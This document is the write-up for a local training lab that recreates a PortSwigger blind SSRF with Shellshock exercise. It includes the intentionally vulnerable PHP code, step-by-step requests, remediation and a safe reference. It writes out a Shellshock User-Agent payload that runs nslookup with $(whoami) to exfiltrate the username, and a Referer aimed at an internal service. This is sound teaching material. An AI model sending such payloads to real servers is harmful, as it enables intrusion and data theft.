# Blind SSRF with Shellshock exploitation

## Origin and objective

This lab is a local white-box reimplementation of PortSwigger Web Security Academy's [Blind SSRF with Shellshock exploitation](https://portswigger.net/web-security/ssrf/blind/lab-shellshock-exploitation) lab.

The objective is to identify that an analytics feature makes a server-side request to the URL supplied in the `Referer` header. The next step is to exploit the fact that the server forwards the request `User-Agent` to an internal service with Shellshock-style behavior, allowing an out-of-band (OOB) callback to be generated.

The local implementation preserves the same conceptual flow:

~~~text
Browser / Burp
    |
    | GET /product.php with attacker-controlled Referer and User-Agent
    v
Public shop server
    | file_get_contents(Referer)
    | forwards User-Agent
    v
Internal Shellshock-style service:8080
    | processes the User-Agent payload
    v
Local OOB collector
    |
    v
interactions.php displays the recorded callback
~~~

The local build uses the Docker service name `lab-01-internal-shellshock` instead of scanning the internal `192.168.0.X` range used by the original lab. The internal target is a regex-based emulator of the Shellshock behavior so the exercise remains deterministic without installing an actually vulnerable Bash version.

Relevant files:

- [Vulnerable product endpoint](app/product.php)
- [Shellshock-style internal target](internal-shellshock/app/index.php)
- [OOB collector](oob-listener/app/collect.php)
- [OOB interaction viewer](oob-listener/app/interactions.php)
- [Burp/OOB evidence screenshots](evidence/)
- [Secure reference implementation](secure-reference/product.php)

## What is `interactions.php` used for?

In a blind SSRF, the internal server may receive the request while its response is not returned to the attacker. An external observation channel is therefore needed to determine whether the payload actually reached the target.

The local lab's OOB channel consists of two components:

1. `collect.php` receives the callback from the internal target and stores the value and timestamp in `/var/lib/oob/interactions.json`.
2. `interactions.php` reads that JSON file and returns the recorded callbacks as JSON.

In other words, opening `http://localhost:8181/interactions.php` after sending the payload is how the OOB evidence is viewed. This endpoint does not perform the SSRF, execute the payload, or act as the internal target. It only displays interactions that have already been recorded.

Example successful result:

~~~json
[
  {
    "value": "www-data.training.oob",
    "time": "2026-09-05T16:03:23+00:00"
  }
]
~~~

`www-data` is the operating-system user under which Apache/PHP runs in the internal container. `training.oob` is the token supplied by the player in the payload.

## Why does the local build not use Burp Collaborator?

The original lab uses Burp Collaborator, an OOB service operated by PortSwigger. The player obtains a Collaborator subdomain, places it in the payload, and then views DNS/HTTP interactions in Burp.

The local build uses its own collector for the following reasons:

- It runs fully offline in Docker.
- It does not depend on an account, access permission, or Collaborator availability.
- The result is deterministic and suitable for white-box and local testing.
- It preserves the OOB concept: the payload does not return data in the primary response, but creates an interaction through a separate channel.

Functionally, `interactions.php` is the local equivalent of the Collaborator interaction view, while `collect.php` is the callback receiver. It is not a copy of the Collaborator infrastructure and does not generate a real Internet DNS query.

## Build and start the lab with Docker

Open PowerShell or a terminal in the `SSRF` directory, which is the directory containing `docker-compose.yml`.

~~~powershell
docker compose up --build -d
~~~

Open:

- Shop: http://localhost:8101
- OOB interaction viewer: http://localhost:8181/interactions.php

After completing the lab, stop the topic with:

~~~powershell
docker compose down
~~~

## Request baseline

Visit the following URL normally:

~~~text
http://localhost:8101/product.php?productId=1
~~~

Alternatively, open a product from the shop and intercept the request with Burp Proxy. Before changing any headers, the product page should render normally and `interactions.php` should contain no new callback.

This baseline confirms that the product functionality works before individual request components are modified.

## Root cause in the vulnerable source

The vulnerable source is [app/product.php](app/product.php). It contains two key issues:

~~~php
// INTENTIONAL VULNERABILITY: the analytics component fetches the user-controlled
// Referer URL from the server and forwards the request User-Agent.
$referer = trim($_SERVER['HTTP_REFERER'] ?? '');
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'WeLikeToShop/1.0';
if ($referer !== '' && filter_var($referer, FILTER_VALIDATE_URL)) {
    $context = stream_context_create([
        'http' => [
            'header' => "User-Agent: " . str_replace(["\r", "\n"], '', $userAgent) . "\r\n",
        ],
    ]);
    @file_get_contents($referer, false, $context);
}
~~~

### SSRF sink - `file_get_contents()`

The primary SSRF sink is:

~~~php
@file_get_contents($referer, false, $context);
~~~

`$referer` originates from `$_SERVER['HTTP_REFERER']`, which is supplied by the client. PHP's HTTP stream wrapper then makes the server issue a request to that URL. The source-to-sink flow is:

~~~text
Source: $_SERVER['HTTP_REFERER']
    |
    v
Weak validation: FILTER_VALIDATE_URL
    |
    v
Sink: @file_get_contents($referer, false, $context)
~~~

The problem is not the function name itself. The vulnerability is that the function receives a fully attacker-controlled URL and performs the request from the public shop container's network namespace.

### Issue 1 - Server-side fetch to a client-controlled URL

The client-controlled `Referer` value is used as the destination of a server-side request. `FILTER_VALIDATE_URL` checks URL syntax only; it does not establish that the destination host is safe.

### Issue 2 - Forwarding an attacker-controlled header

The incoming `User-Agent` is copied into the internal request. This creates a bridge through which an attacker can deliver controlled data to a service that the browser cannot access directly.

### Issue 3 - Shellshock-style behavior in the internal target

The internal target in [internal-shellshock/app/index.php](internal-shellshock/app/index.php) emulates CGI/Shellshock behavior by recognizing a function-definition prefix and an OOB token. It does not execute real Bash; this controlled emulator preserves the learning data flow without introducing an actually vulnerable binary into Docker.

## Step-by-step reproduction

This investigation intentionally does not start with the final payload. Each step tests a small hypothesis and explains what the result proves.

### Step 1 - Confirm the endpoint baseline

Send a normal request:

~~~http
GET /product.php?productId=1 HTTP/1.1
Host: localhost:8101
~~~

Result: the product page renders normally. There is no evidence of SSRF yet; we only know that the endpoint accepts the request and returns product content.

### Step 2 - Place a URL in `Referer`

Intercept the request in Burp Repeater and add a valid URL to the `Referer` header:

~~~http
Referer: http://lab-01-internal-shellshock:8080/
~~~

Keep the `User-Agent` at its normal value and send the request.

The browser still receives a normal product page. This does not mean the server ignored `Referer`. According to the source, PHP called `file_get_contents()` for the URL in the header, but the internal service response was not echoed back to the client.

![Step 2 - Referer points to the internal service](evidence/step-2-referer-forwarded.png)

The URL `http://lab-01-internal-shellshock:8080/` is used because it identifies the internal service on the Docker network. In this local lab, Docker DNS allows the public shop container to resolve the service name; the external browser does not need to and cannot resolve that name directly.

When the public shop processes the request, `$referer` contains this URL and `file_get_contents($referer, false, $context)` becomes the request sink that sends traffic to the internal service. This demonstrates that the server, rather than the browser, is acting as the HTTP client.

This is consistent with blind SSRF: the server may send the request, but the target response is not visible in the response observed by the attacker.

### Step 3 - Check whether the internal service receives `User-Agent`

Replace `User-Agent` with a harmless marker:

~~~http
User-Agent: SSRF_TEST
~~~

This marker does not contain Shellshock syntax or an OOB token. The product page remains normal and no new interaction is recorded.

![Step 3 - User-Agent marker and internal Referer](evidence/step-3-user-agent-marker.png)

![Step 3 - No OOB interaction yet](evidence/step-3-oob-empty.png)

This result tells us:

- The primary HTTP response is not a reliable observation channel.
- A secondary signal is needed to prove that the header reached the internal target.
- The target reads `HTTP_USER_AGENT`, while the public endpoint explicitly forwards that header.

### Step 4 - Test the Shellshock function prefix

Shellshock is associated with a function definition being passed through a CGI environment variable. Test only the prefix first, without a command:

~~~http
User-Agent: () { :; };
~~~

The prefix means:

- `() { ... }` has the shape of a function definition that affected Bash parsers could process from the environment.
- `:` is a no-op command.
- `;` terminates the function definition.

In the local lab, this prefix alone does not generate a callback because the emulator requires both a command and an OOB token. This is expected: the payload shape has been tested, but no observable action has been supplied.

### Step 5 - Add the command without an OOB token

Next, add a command intended to generate a DNS lookup:

~~~http
User-Agent: () { :; }; /usr/bin/nslookup $(whoami)
~~~

Each part has a purpose:

- `/usr/bin/nslookup` is a DNS lookup utility. In the original lab, the DNS lookup carries data to the Collaborator channel.
- `$(whoami)` is command substitution; a shell would replace it with the username of the process.
- There is still no domain suffix, so there is no specific DNS/OOB destination to observe.

The local lab still shows no interaction. This is intentional: the command exists, but the exfiltration channel is incomplete.

### Step 6 - Complete the payload and confirm blind SSRF through OOB

Add a token after the `whoami` value:

~~~http
User-Agent: () { :; }; /usr/bin/nslookup $(whoami).training.oob
~~~

Keep `Referer` pointed at the internal service:

~~~http
Referer: http://lab-01-internal-shellshock:8080/
~~~

Send the request and open:

~~~text
http://localhost:8181/interactions.php
~~~

Expected result:

~~~json
[
  {
    "value": "www-data.training.oob"
  }
]
~~~

![Step 6 - Request containing the final payload](evidence/step-6-final-request.png)

![Step 6 - Recorded OOB interaction](evidence/step-6-oob-interaction.png)

Why the final payload works:

1. `Referer` causes the public shop to make a server-side request to `lab-01-internal-shellshock:8080`.
2. The public shop copies the original `User-Agent` into the internal request.
3. `() { :; };` matches the function-definition form associated with Shellshock.
4. `/usr/bin/nslookup` represents the action that creates the DNS/OOB interaction.
5. `$(whoami)` supplies the process username. In the local container, the equivalent value is simulated as `www-data`.
6. `.training.oob` is the token used to identify this lab interaction.
7. The internal emulator sends the equivalent value to `collect.php`.
8. `collect.php` stores the interaction in JSON, and `interactions.php` displays the evidence.

Important: the local emulator does not execute `whoami` or `nslookup` through a real Bash shell. It safely recognizes the expected pattern and records `www-data.<token>` to model the observation channel from the original lab.

## Detailed attack data flow

~~~text
[1] Attacker / Burp Repeater
    GET /product.php?productId=1
    Referer: http://lab-01-internal-shellshock:8080/
    User-Agent: () { :; }; /usr/bin/nslookup $(whoami).training.oob
          |
          v
[2] Public shop: app/product.php
    Reads HTTP_REFERER and HTTP_USER_AGENT
    Performs only FILTER_VALIDATE_URL validation
          |
          v
[3] Server-side request
    SSRF sink: @file_get_contents($referer, false, $context)
    Referer becomes the request target
    User-Agent is forwarded to the internal service
          |
          v
[4] Internal Shellshock-style service
    Receives User-Agent
    Checks the function prefix, command, and OOB token
          |
          v
[5] OOB callback
    Creates the equivalent value www-data.training.oob
    Calls http://lab-01-oob-listener/collect.php?value=...
          |
          v
[6] OOB collector: collect.php
    Writes the value and timestamp to interactions.json
          |
          v
[7] Player opens interactions.php
    Reads the JSON and observes the callback
          |
          v
[8] Conclusion
    Blind SSRF reached the internal service and triggered downstream behavior
~~~

The exploit chain requires all of the following:

~~~text
The attacker controls the URL in Referer
        +
The public server fetches that URL server-side
        +
User-Agent is forwarded to the internal target
        +
The internal target has Shellshock-style behavior
        +
An OOB channel is available for observation
        =
Blind SSRF combined with Shellshock
~~~

If any condition is removed, such as forwarding `User-Agent` or providing an OOB channel, the product response may still look normal but the exploit chain will not produce evidence.

## Vulnerable code versus safe code

The vulnerable source is [app/product.php](app/product.php). The two most dangerous operations are:

~~~php
// VULNERABLE: attacker-controlled Referer becomes a server-side request target.
$referer = trim($_SERVER['HTTP_REFERER'] ?? '');
...
@file_get_contents($referer, false, $context);

// VULNERABLE: attacker-controlled User-Agent is forwarded to the internal target.
'header' => "User-Agent: " . $userAgent . "\r\n",
~~~

`FILTER_VALIDATE_URL` checks syntax only. It is not a host allowlist and does not prevent requests to private IPs, loopback, Docker bridge networks, metadata endpoints, or redirects to internal addresses.

The safe reference is [secure-reference/product.php](secure-reference/product.php). It is not copied into the Docker webroot and exists only for comparison. The safe version does not fetch a client-controlled `Referer` or forward arbitrary headers.

| Security concern | Vulnerable code | Safer implementation |
| --- | --- | --- |
| Request URL | Directly fetches `HTTP_REFERER` | Do not fetch a client-supplied URL; use a fixed analytics destination |
| URL validation | Uses only `FILTER_VALIDATE_URL` | Use a fixed destination and enforce a network policy |
| Header forwarding | Forwards arbitrary `User-Agent` | Construct internal headers from trusted, fixed values |
| Network boundary | Container can reach internal services | Apply egress filtering and deny private/loopback/link-local ranges |
| Downstream Shellshock | CGI trusts header data | Patch or remove vulnerable Bash/CGI components |
| OOB visibility | Callback data may be missed | Log safely on the server; do not use attacker-controlled callbacks in production |

## Remediation guidance

Do not use `Referer` as an analytics URL. If the application needs to call an analytics service, the destination must be configured server-side:

~~~php
<?php
// SAFE: the destination is fixed by server configuration, not by a request header.
$analyticsUrl = 'https://analytics.example.internal/collect';

$context = stream_context_create([
    'http' => [
        'method' => 'POST',
        'timeout' => 2,
        'ignore_errors' => true,
        'header' => "Content-Type: application/json\r\n",
        'content' => json_encode([
            'path' => $_SERVER['REQUEST_URI'] ?? '/',
        ], JSON_THROW_ON_ERROR),
    ],
]);

@file_get_contents($analyticsUrl, false, $context);
~~~

If dynamic URLs are strictly required, combine a strict allowlist, single-pass URL canonicalization, DNS resolution followed by IP validation, redirect controls, blocking of private/loopback/link-local/metadata ranges, port restrictions, and an egress firewall. Never forward attacker-controlled headers directly to internal services.

## Root cause and impact

The direct root cause is that the public shop performs a server-side request to the URL in `Referer` and then forwards `User-Agent` to the internal target. When the internal target exhibits Shellshock-style behavior, blind SSRF becomes an entry point for a downstream vulnerability.

The lab impact is an OOB callback containing the username of the internal process. In a real system, a similar chain could lead to:

- Discovery and access to services available only on internal networks.
- Requests to non-public administrative endpoints.
- Exploitation of vulnerabilities in downstream services.
- Access to cloud metadata or sensitive data.
- Command execution if the downstream component is genuinely vulnerable to Shellshock.

## Conclusion

Blind SSRF does not need to return the internal server's response to the browser. If the public server can reach an internal service and an OOB channel is available, an attacker can still prove that the request occurred and trigger downstream behavior.

This lab progresses from a baseline, to testing `Referer`, to checking header forwarding, to testing the Shellshock prefix, to adding the command, and finally to completing the OOB token in Step 6. `interactions.php` provides local evidence equivalent to viewing an interaction in Burp Collaborator in the original lab.
